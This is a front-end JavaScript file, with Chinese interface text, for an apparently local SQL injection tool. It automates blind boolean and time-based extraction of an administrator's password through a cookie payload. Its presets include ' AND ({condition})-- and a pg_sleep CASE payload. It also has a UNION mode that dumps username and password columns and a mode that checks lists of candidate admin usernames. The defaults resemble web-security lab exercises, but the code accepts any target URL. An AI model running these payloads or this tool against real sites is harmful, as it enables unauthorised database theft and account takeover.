(function () {
  "use strict";

  var meta = document.querySelector('meta[name="csrf-token"]');
  var csrfToken = meta ? meta.getAttribute("content") || "" : "";

  function $(id) {
    return document.getElementById(id);
  }

  var el = {
    url: $("url"),
    cookieTemplate: $("cookie-template"),
    insertPayloadBtn: $("insert-payload-btn"),
    successFlag: $("success-flag"),
    table: $("table"),
    column: $("column"),
    whereClause: $("where-clause"),
    payloadTemplate: $("payload-template"),
    sleepSeconds: $("sleep-seconds"),
    timeThreshold: $("time-threshold"),
    presetMysql: $("preset-mysql"),
    presetPgsqlTime: $("preset-pgsql-time"),
    maxLength: $("max-length"),
    charMin: $("char-min"),
    charMax: $("char-max"),
    delay: $("delay"),
    timeout: $("timeout"),
    retries: $("retries"),
    proxy: $("proxy"),
    startBtn: $("start-btn"),
    stopBtn: $("stop-btn"),
    copyBtn: $("copy-btn"),
    errorBox: $("error-box"),
    kpiLength: $("kpi-length"),
    kpiRequests: $("kpi-requests"),
    kpiErrors: $("kpi-errors"),
    kpiStatus: $("kpi-status"),
    progressBar: $("progress-bar"),
    progressLabel: $("progress-label"),
    progressPos: $("progress-pos"),
    passwordBox: $("password-box"),
  };

  var state = {
    jobId: null,
    timer: null,
    polling: false,
    running: false,
    extracted: "",
    copyResetTimer: null,
  };

  function parseNumericInput(inputEl, fallback) {
    if (!inputEl) return fallback;
    var raw = String(inputEl.value || "").trim();
    if (raw === "") return fallback;
    var num = Number(raw);
    return Number.isFinite(num) ? num : fallback;
  }

  function showError(message) {
    if (!el.errorBox) return;
    el.errorBox.textContent = message;
    el.errorBox.classList.remove("hidden");
  }

  function clearError() {
    if (!el.errorBox) return;
    el.errorBox.textContent = "";
    el.errorBox.classList.add("hidden");
  }

  function setExtracted(value) {
    state.extracted = value ? String(value) : "";
    if (el.passwordBox) {
      el.passwordBox.textContent = state.extracted || "—";
    }
    if (el.copyBtn) {
      el.copyBtn.disabled = !state.extracted;
      if (!state.extracted) {
        if (state.copyResetTimer) {
          clearTimeout(state.copyResetTimer);
          state.copyResetTimer = null;
        }
        el.copyBtn.textContent = "复制结果";
      }
    }
  }

  function getMode() {
    var active = document.querySelector(".tab-btn.active[data-mode]");
    return active ? active.getAttribute("data-mode") : "boolean";
  }

  function setMode(mode) {
    var tabs = document.querySelectorAll(".tab-btn[data-mode]");
    for (var i = 0; i < tabs.length; i++) {
      var isActive = tabs[i].getAttribute("data-mode") === mode;
      tabs[i].classList.toggle("active", isActive);
      tabs[i].setAttribute("aria-selected", isActive ? "true" : "false");
    }
    var panes = document.querySelectorAll("#mode-boolean, #mode-time");
    for (var j = 0; j < panes.length; j++) {
      var isOn = panes[j].id === "mode-" + mode;
      panes[j].classList.toggle("active", isOn);
    }
  }

  function syncModeUi() {
    setMode(getMode());
  }

  function collect() {
    return {
      url: el.url.value.trim(),
      cookie_template: el.cookieTemplate.value.trim(),
      success_flag: el.successFlag.value.trim() || "Welcome back",
      table: el.table.value.trim() || "users",
      column: el.column.value.trim() || "password",
      where_clause: el.whereClause.value.trim() || "username='administrator'",
      payload_template: (el.payloadTemplate.value || "").trim() || "' AND ({condition})--;",
      mode: getMode(),
      sleep_seconds: parseNumericInput(el.sleepSeconds, 2),
      time_threshold: parseNumericInput(el.timeThreshold, 0.6),
      max_length: parseNumericInput(el.maxLength, 80),
      char_min: parseNumericInput(el.charMin, 32),
      char_max: parseNumericInput(el.charMax, 126),
      delay: parseNumericInput(el.delay, 0),
      timeout: parseNumericInput(el.timeout, 10),
      retries: parseNumericInput(el.retries, 2),
      proxy: el.proxy.value.trim(),
    };
  }

  function setRunning(running) {
    state.running = running;
    el.startBtn.disabled = running;
    el.stopBtn.disabled = !running;
    el.startBtn.textContent = running ? "提取中…" : "开始提取";
  }

  function readJsonSafe(resp) {
    return resp.text().then(function (text) {
      var data = {};
      if (text) {
        try {
          data = JSON.parse(text);
        } catch (_err) {
          data = {};
        }
      }
      return { ok: resp.ok, status: resp.status, data: data };
    });
  }

  function isCancelledJob(job) {
    return (
      job.status === "stopped" ||
      job.status === "cancelled" ||
      (job.status === "error" && job.error === "任务已被取消")
    );
  }

  function render(job) {
    var cancelled = isCancelledJob(job);

    el.kpiLength.textContent = job.length ? String(job.length) : "—";
    el.kpiRequests.textContent = String(job.requests || 0);
    el.kpiErrors.textContent = String(job.errors || 0);

    var statusText = "待启动";
    if (cancelled) statusText = "已停止";
    else if (job.status === "running") statusText = "提取中";
    else if (job.status === "stopping") statusText = "正在停止";
    else if (job.status === "done") statusText = "完成";
    else if (job.status === "error") statusText = "出错";
    el.kpiStatus.textContent = statusText;

    setExtracted(job.password || "");

    var length = job.length || 0;
    var pos = job.pos || 0;
    if (length > 0) {
      el.progressBar.max = length;
      el.progressBar.value = Math.min(pos, length);
      el.progressLabel.textContent = job.stage === "length" ? "正在猜解长度…" : "正在逐字符提取";
      el.progressPos.textContent = pos + " / " + length;
    } else {
      el.progressBar.max = 100;
      el.progressBar.value = job.status === "running" || job.status === "stopping" ? 5 : 0;
      el.progressLabel.textContent =
        job.status === "running" || job.status === "stopping" ? "正在猜解长度…" : "尚未开始";
      el.progressPos.textContent = "0 / 0";
    }

    if (cancelled) {
      clearError();
      el.progressLabel.textContent = "已手动停止";
      setRunning(false);
      stopPolling();
      return false;
    }

    if (job.status === "error" && job.error) {
      showError(job.error);
    }
    if (job.status === "done" || job.status === "error") {
      setRunning(false);
      if (job.status === "done") {
        el.progressLabel.textContent = "提取完成";
      }
      stopPolling();
      return false;
    }

    return true;
  }

  function stopPolling() {
    state.polling = false;
    if (state.timer) {
      clearTimeout(state.timer);
      state.timer = null;
    }
  }

  function schedulePoll(delayMs) {
    if (!state.polling || !state.jobId) return;
    if (state.timer) {
      clearTimeout(state.timer);
    }
    state.timer = setTimeout(pollOnce, delayMs);
  }

  function pollOnce() {
    if (!state.polling || !state.jobId) return;
    fetch("/tools/sqli/api/progress/" + encodeURIComponent(state.jobId))
      .then(readJsonSafe)
      .then(function (result) {
        if (!state.polling) return;
        if (!result.ok) {
          showError(result.data.error || "查询进度失败（HTTP " + result.status + "）");
          setRunning(false);
          stopPolling();
          return;
        }
        var shouldContinue = render(result.data);
        if (shouldContinue && state.polling) {
          schedulePoll(800);
        }
      })
      .catch(function () {
        if (!state.polling) return;
        showError("网络异常，进度轮询中断");
        setRunning(false);
        stopPolling();
      });
  }

  function resetIdleProgress() {
    el.kpiStatus.textContent = "待启动";
    el.progressBar.max = 100;
    el.progressBar.value = 0;
    el.progressLabel.textContent = "尚未开始";
    el.progressPos.textContent = "0 / 0";
  }

  function start() {
    clearError();
    var payload = collect();

    if (!payload.url) {
      showError("请填写目标 URL");
      el.url.focus();
      return;
    }
    if (!payload.cookie_template) {
      showError("请填写 Cookie 模板");
      el.cookieTemplate.focus();
      return;
    }
    if (payload.cookie_template.indexOf("{payload}") === -1) {
      showError("Cookie 模板里没有找到 {payload} 占位符");
      el.cookieTemplate.focus();
      return;
    }

    stopPolling();
    setRunning(true);
    setExtracted("");
    el.progressBar.max = 100;
    el.progressBar.value = 5;
    el.progressLabel.textContent = "正在启动…";
    el.progressPos.textContent = "0 / 0";
    el.kpiStatus.textContent = "启动中";

    fetch("/tools/sqli/api/run", {
      method: "POST",
      headers: {
        "Content-Type": "application/json",
        "X-CSRF-Token": csrfToken,
      },
      body: JSON.stringify(payload),
    })
      .then(readJsonSafe)
      .then(function (result) {
        if (!result.ok) {
          showError(result.data.error || "启动失败（HTTP " + result.status + "）");
          setRunning(false);
          resetIdleProgress();
          return;
        }
        state.jobId = result.data.job_id;
        state.polling = true;
        schedulePoll(150);
      })
      .catch(function () {
        showError("无法连接本地服务");
        setRunning(false);
        resetIdleProgress();
      });
  }

  function stop() {
    if (!state.jobId) return;
    fetch("/tools/sqli/api/stop/" + encodeURIComponent(state.jobId), {
      method: "POST",
      headers: { "X-CSRF-Token": csrfToken },
    })
      .then(readJsonSafe)
      .then(function (result) {
        if (!result.ok || result.data.error) {
          showError(result.data.error || "停止请求失败（HTTP " + result.status + "）");
        } else {
          el.kpiStatus.textContent = "正在停止";
          el.stopBtn.disabled = true;
        }
      })
      .catch(function () {
        showError("停止请求发送失败");
      });
  }

  function markCopied() {
    if (!el.copyBtn) return;
    el.copyBtn.textContent = "已复制";
    if (state.copyResetTimer) {
      clearTimeout(state.copyResetTimer);
    }
    state.copyResetTimer = setTimeout(function () {
      if (el.copyBtn) {
        el.copyBtn.textContent = "复制结果";
      }
      state.copyResetTimer = null;
    }, 1500);
  }

  function copyFallback(text) {
    var temp = document.createElement("textarea");
    temp.value = text;
    temp.setAttribute("readonly", "");
    document.body.appendChild(temp);
    temp.select();
    var ok = false;
    try {
      ok = document.execCommand("copy");
    } catch (_err) {
      ok = false;
    }
    document.body.removeChild(temp);
    return ok;
  }

  function copyResult() {
    if (!state.extracted) return;
    if (navigator.clipboard && typeof navigator.clipboard.writeText === "function") {
      navigator.clipboard
        .writeText(state.extracted)
        .then(markCopied)
        .catch(function () {
          if (copyFallback(state.extracted)) {
            markCopied();
          } else {
            showError("复制失败，请手动选中结果文本复制");
          }
        });
      return;
    }
    if (copyFallback(state.extracted)) {
      markCopied();
    } else {
      showError("复制失败，请手动选中结果文本复制");
    }
  }

  function insertPayloadPlaceholder() {
    var box = el.cookieTemplate;
    if (!box) return;
    var token = "{payload}";
    var val = box.value || "";
    var existing = val.indexOf(token);
    if (existing !== -1) {
      box.focus();
      if (typeof box.setSelectionRange === "function") {
        box.setSelectionRange(existing, existing + token.length);
      }
      return;
    }
    var startPos = typeof box.selectionStart === "number" ? box.selectionStart : val.length;
    var endPos = typeof box.selectionEnd === "number" ? box.selectionEnd : startPos;
    box.value = val.slice(0, startPos) + token + val.slice(endPos);
    box.focus();
    if (typeof box.setSelectionRange === "function") {
      var caret = startPos + token.length;
      box.setSelectionRange(caret, caret);
    }
    clearError();
  }

  if (el.insertPayloadBtn) {
    el.insertPayloadBtn.addEventListener("mousedown", function (e) {
      e.preventDefault();
    });
    el.insertPayloadBtn.addEventListener("click", insertPayloadPlaceholder);
  }
  if (el.startBtn) el.startBtn.addEventListener("click", start);
  if (el.stopBtn) el.stopBtn.addEventListener("click", stop);
  if (el.copyBtn) el.copyBtn.addEventListener("click", copyResult);

  var modeTabs = document.querySelectorAll(".tab-btn[data-mode]");
  for (var mi = 0; mi < modeTabs.length; mi++) {
    modeTabs[mi].addEventListener("click", function () {
      setMode(this.getAttribute("data-mode"));
    });
  }

  if (el.presetMysql) {
    el.presetMysql.addEventListener("click", function () {
      if (el.payloadTemplate) {
        el.payloadTemplate.value = "' AND ({condition})--;";
      }
      setMode("boolean");
      clearError();
    });
  }

  if (el.presetPgsqlTime) {
    el.presetPgsqlTime.addEventListener("click", function () {
      if (el.payloadTemplate) {
        el.payloadTemplate.value =
          "'||(SELECT CASE WHEN ({condition}) THEN pg_sleep({sleep}) ELSE pg_sleep(0) END)--";
      }
      setMode("time");
      clearError();
    });
  }

  syncModeUi();

  // ===== 一级 tab：盲注 / 管理员定位 =====
  function setTask(task) {
    var tabs = document.querySelectorAll(".tab-btn[data-task]");
    for (var i = 0; i < tabs.length; i++) {
      var on = tabs[i].getAttribute("data-task") === task;
      tabs[i].classList.toggle("active", on);
      tabs[i].setAttribute("aria-selected", on ? "true" : "false");
    }
    var blind = document.getElementById("task-blind");
    var names = document.getElementById("task-names");
    if (blind) blind.classList.toggle("active", task === "blind");
    if (names) names.classList.toggle("active", task === "names");
    var prog = document.getElementById("progress-panel");
    if (prog) prog.classList.toggle("hidden", task === "names");
  }

  var taskTabs = document.querySelectorAll(".tab-btn[data-task]");
  for (var ti = 0; ti < taskTabs.length; ti++) {
    taskTabs[ti].addEventListener("click", function () {
      setTask(this.getAttribute("data-task"));
    });
  }

  // ===== 名单判据 tab =====
  function getNamesMode() {
    var active = document.querySelector(".tab-btn.active[data-nmode]");
    return active ? active.getAttribute("data-nmode") : "boolean";
  }

  function setNamesMode(mode) {
    var tabs = document.querySelectorAll(".tab-btn[data-nmode]");
    for (var i = 0; i < tabs.length; i++) {
      var on = tabs[i].getAttribute("data-nmode") === mode;
      tabs[i].classList.toggle("active", on);
      tabs[i].setAttribute("aria-selected", on ? "true" : "false");
    }
    var boolPane = document.getElementById("n-mode-boolean");
    var timePane = document.getElementById("n-mode-time");
    if (boolPane) boolPane.classList.toggle("active", mode === "boolean");
    if (timePane) timePane.classList.toggle("active", mode === "time");
  }

  var nmodeTabs = document.querySelectorAll(".tab-btn[data-nmode]");
  for (var ni = 0; ni < nmodeTabs.length; ni++) {
    nmodeTabs[ni].addEventListener("click", function () {
      setNamesMode(this.getAttribute("data-nmode"));
    });
  }

  // ===== 名单判定：开始 / 停止 / 轮询 =====
  var namesState = { jobId: null, timer: null };

  function namesError(msg) {
    var box = document.getElementById("n-error-box");
    if (box) {
      box.textContent = msg;
      box.classList.remove("hidden");
    }
  }

  function namesClearError() {
    var box = document.getElementById("n-error-box");
    if (box) {
      box.textContent = "";
      box.classList.add("hidden");
    }
  }

  function namesCollect() {
    function val(id, fb) {
      var e = document.getElementById(id);
      return e ? e.value.trim() : fb;
    }
    function num(id, fb) {
      var e = document.getElementById(id);
      if (!e) return fb;
      var n = Number(e.value);
      return Number.isFinite(n) ? n : fb;
    }
    return {
      url: val("n-url", ""),
      cookie_template: val("n-cookie-template", ""),
      payload_template: val("n-payload-template", "") || "' AND ({condition})--;",
      condition_template: val("n-condition-template", ""),
      names_text: (document.getElementById("n-names-text") || {}).value || "",
      mode: getNamesMode(),
      success_flag: val("n-success-flag", "Welcome back"),
      sleep_seconds: num("n-sleep-seconds", 2),
      time_threshold: num("n-time-threshold", 0.6),
    };
  }

  function namesRender(job) {
    var prog = document.getElementById("n-progress");
    var text = document.getElementById("n-progress-text");
    var hits = document.getElementById("n-hits");
    if (prog) prog.classList.remove("hidden");
    if (text) {
      text.textContent =
        "已查 " + (job.checked || 0) + " / " + (job.total || 0) +
        "，当前：" + (job.current || "—") +
        "，状态：" + (job.status === "done" ? "完成" : job.status === "error" ? "出错" : "判定中");
    }
    if (hits) {
      var list = job.hits || [];
      hits.textContent = list.length ? list.join("、") : "—";
    }
  }

  function namesPoll() {
    if (!namesState.jobId) return;
    fetch("/tools/sqli/api/progress/" + namesState.jobId, { credentials: "same-origin" })
      .then(function (r) { return r.json(); })
      .then(function (job) {
        namesRender(job);
        if (job.status === "running" || job.status === "stopping") {
          namesState.timer = setTimeout(namesPoll, 500);
        } else {
          namesState.jobId = null;
          var sb = document.getElementById("n-start-btn");
          var tb = document.getElementById("n-stop-btn");
          if (sb) { sb.disabled = false; sb.textContent = "开始判定"; }
          if (tb) tb.disabled = true;
        }
      })
      .catch(function () {
        namesState.timer = setTimeout(namesPoll, 1000);
      });
  }

  function namesStart() {
    namesClearError();
    var body = namesCollect();
    if (!body.url) return namesError("请填目标 URL");
    if (!body.cookie_template) return namesError("请填 Cookie 模板");
    if (!body.condition_template) return namesError("请填判定条件");
    if (!body.names_text.trim()) return namesError("名单为空");

    var sb = document.getElementById("n-start-btn");
    var tb = document.getElementById("n-stop-btn");
    if (sb) { sb.disabled = true; sb.textContent = "判定中…"; }
    if (tb) tb.disabled = false;

    fetch("/tools/sqli/api/check-names", {
      method: "POST",
      credentials: "same-origin",
      headers: {
        "Content-Type": "application/json",
        "X-CSRF-Token": csrfToken,
      },
      body: JSON.stringify(body),
    })
      .then(readJsonSafe)
      .then(function (res) {
        if (!res.ok) {
          if (sb) { sb.disabled = false; sb.textContent = "开始判定"; }
          if (tb) tb.disabled = true;
          namesError((res.data && res.data.error) || "启动失败");
          return;
        }
        namesState.jobId = res.data.job_id;
        namesPoll();
      })
      .catch(function () {
        if (sb) { sb.disabled = false; sb.textContent = "开始判定"; }
        if (tb) tb.disabled = true;
        namesError("网络异常");
      });
  }

  function namesStop() {
    if (!namesState.jobId) return;
    fetch("/tools/sqli/api/stop/" + namesState.jobId, {
      method: "POST",
      credentials: "same-origin",
      headers: { "X-CSRF-Token": csrfToken },
    }).catch(function () {});
  }

  var nStart = document.getElementById("n-start-btn");
  var nStop = document.getElementById("n-stop-btn");
  if (nStart) nStart.addEventListener("click", namesStart);
  if (nStop) nStop.addEventListener("click", namesStop);

  // ===== 二级 tab：名单判定 / UNION 拖库 =====
  function setNSub(sub) {
    var tabs = document.querySelectorAll(".tab-btn[data-nsub]");
    for (var i = 0; i < tabs.length; i++) {
      var on = tabs[i].getAttribute("data-nsub") === sub;
      tabs[i].classList.toggle("active", on);
      tabs[i].setAttribute("aria-selected", on ? "true" : "false");
    }
    var namesPane = document.getElementById("nsub-names");
    var unionPane = document.getElementById("nsub-union");
    if (namesPane) namesPane.classList.toggle("active", sub === "names");
    if (unionPane) unionPane.classList.toggle("active", sub === "union");
  }

  var nsubTabs = document.querySelectorAll(".tab-btn[data-nsub]");
  for (var si = 0; si < nsubTabs.length; si++) {
    nsubTabs[si].addEventListener("click", function () {
      setNSub(this.getAttribute("data-nsub"));
    });
  }

  // ===== UNION 拖库 =====
  function unionError(msg) {
    var box = document.getElementById("u-error-box");
    if (box) {
      box.textContent = msg;
      box.classList.remove("hidden");
    }
  }

  function unionRender(rows) {
    var wrap = document.getElementById("u-table-wrap");
    var box = document.getElementById("u-result");
    if (!wrap || !box) return;
    box.classList.remove("hidden");
    wrap.textContent = "";

    if (!rows.length) {
      wrap.textContent = "没有数据";
      return;
    }

    var table = document.createElement("table");
    table.className = "data-table";
    var head = document.createElement("tr");
    ["用户名", "密码", "提示"].forEach(function (label) {
      var th = document.createElement("th");
      th.textContent = label;
      head.appendChild(th);
    });
    table.appendChild(head);

    rows.forEach(function (row) {
      var tr = document.createElement("tr");
      [
        row.username || "",
        row.password || "",
        (row.hints || []).join(" · "),
      ].forEach(function (cell) {
        var td = document.createElement("td");
        td.textContent = cell;
        tr.appendChild(td);
      });
      table.appendChild(tr);
    });

    wrap.appendChild(table);
  }

  var uStart = document.getElementById("u-start-btn");
  if (uStart) {
    uStart.addEventListener("click", function () {
      var errBox = document.getElementById("u-error-box");
      if (errBox) {
        errBox.textContent = "";
        errBox.classList.add("hidden");
      }

      function val(id) {
        var e = document.getElementById(id);
        return e ? e.value.trim() : "";
      }

      var body = {
        url_template: val("u-url-template"),
        table: val("u-table") || "users",
        fields: val("u-fields") || "username,password",
        payload_template:
          val("u-payload-template") || "' UNION SELECT {fields} FROM {table}--",
      };
      if (!body.url_template) return unionError("请填 URL 模板");

      fetch("/tools/sqli/api/union-dump", {
        method: "POST",
        credentials: "same-origin",
        headers: {
          "Content-Type": "application/json",
          "X-CSRF-Token": csrfToken,
        },
        body: JSON.stringify(body),
      })
        .then(readJsonSafe)
        .then(function (res) {
          if (!res.ok) {
            unionError((res.data && res.data.error) || "拖库失败");
            return;
          }
          unionRender((res.data && res.data.rows) || []);
        })
        .catch(function () {
          unionError("网络异常");
        });
    });
  }

  var nExtract = document.getElementById("n-extract-btn");
  if (nExtract) {
    nExtract.addEventListener("click", function () {
      namesClearError();
      var paste = document.getElementById("n-html-paste");
      var target = document.getElementById("n-names-text");
      if (!paste || !target) return;
      var html = paste.value || "";
      if (!html.trim()) return namesError("先把响应包 HTML 贴进来");

      var colEl = document.getElementById("n-extract-column");
      var column = colEl ? Number(colEl.value) || 0 : 0;

      fetch("/tools/sqli/api/extract-names", {
        method: "POST",
        credentials: "same-origin",
        headers: {
          "Content-Type": "application/json",
          "X-CSRF-Token": csrfToken,
        },
        body: JSON.stringify({ html: html, column: column }),
      })
        .then(readJsonSafe)
        .then(function (res) {
          if (!res.ok) {
            namesError((res.data && res.data.error) || "提取失败");
            return;
          }
          var names = (res.data && res.data.names) || [];
          target.value = names.join("\n");
          if (!names.length) namesError("没提取到内容，检查一下贴的 HTML");
        })
        .catch(function () {
          namesError("网络异常");
        });
    });
  }
})();
